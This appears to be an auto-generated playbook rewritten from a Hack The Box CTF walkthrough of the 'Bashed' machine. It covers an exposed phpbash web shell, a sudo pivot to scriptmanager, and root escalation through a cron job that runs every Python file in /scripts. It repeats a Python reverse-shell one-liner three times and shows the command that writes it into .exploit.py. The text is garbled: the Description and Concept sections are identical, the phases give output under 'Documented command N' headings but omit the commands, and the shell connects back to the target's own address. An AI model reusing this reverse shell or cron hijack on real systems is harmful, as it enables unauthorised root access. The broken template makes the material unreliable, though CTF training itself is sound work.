# Walkthrough

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E67F1291BC1804B4`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Machines/Easy/Bashed/Walkthrough.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/Bashed/Walkthrough.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** CTF 11
**Difficulty:** 

## Description

1,Recon Page check There seems like a phpbash in the web-content, so let's enumerate them. Then i successfully get the phpbash http://{target_ip}/dev/phpbash.php And the /etc/passwd , I found 2 valid user arrexel and scriptmanager the user scriptmanager would be a user to switch and do anything. So, firstly, we need to get the reverse shell and then switch to this user python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("{target_ip}",4444));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);' Then I would directly come to /scripts, and I found the files test.py and test.txt That means, crontab would check all the python file and run it with root. So we just add the reverse shell into this directory and wait for it was worked.

## Concept

1,Recon Page check There seems like a phpbash in the web-content, so let's enumerate them. Then i successfully get the phpbash http://{target_ip}/dev/phpbash.php And the /etc/passwd , I found 2 valid user arrexel and scriptmanager the user scriptmanager would be a user to switch and do anything. So, firstly, we need to get the reverse shell and then switch to this user python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("{target_ip}",4444));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);' Then I would directly come to /scripts, and I found the files test.py and test.txt That means, crontab would check all the python file and run it with root. So we just add the reverse shell into this directory and wait for it was worked.

## Objective

Reproduce the documented solution for Walkthrough and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

nmap, python, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** PORT   STATE SERVICE VERSION
80/tcp open  http    Apache httpd 2.4.18 ((Ubuntu))
|_http-title: Arrexel's Development Site
|_http-server-header: Apache/2.4.18 (Ubuntu)

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 25.25 seconds

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
Matching Defaults entries for www-data on bashed:  
env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin  
  
User www-data may run the following commands on bashed:  
(scriptmanager : scriptmanager) NOPASSWD: ALL

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
/sbin/init noprompt
2024/12/06 04:02:01 CMD: UID=0    PID=1262   | python test.py
2024/12/06 04:02:01 CMD: UID=0    PID=1261   | /bin/sh -c cd /scripts; for f in *.py; do python "$f"; done
2024/12/06 04:02:01 CMD: UID=0    PID=1260   | /usr/sbin/CRON -f
2024/12/06 04:03:01 CMD: UID=0    PID=1265   | python test.py
2024/12/06 04:03:01 CMD: UID=0    PID=1264   | /bin/sh -c cd /scripts; for f in *.py; do python "$f"; done
2024/12/06 04:03:01 CMD: UID=0    PID=1263   | /usr/sbin/CRON -f
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```bash
echo "import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"{target_ip}\",4444));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call([\"/bin/sh\",\"-i\"]);" > .exploit.py
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

**Expected:** crontab -l
* * * * * cd /scripts; for f in *.py; do python "$f"; done

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Machines/Easy/Bashed/Walkthrough.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/Bashed/Walkthrough.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
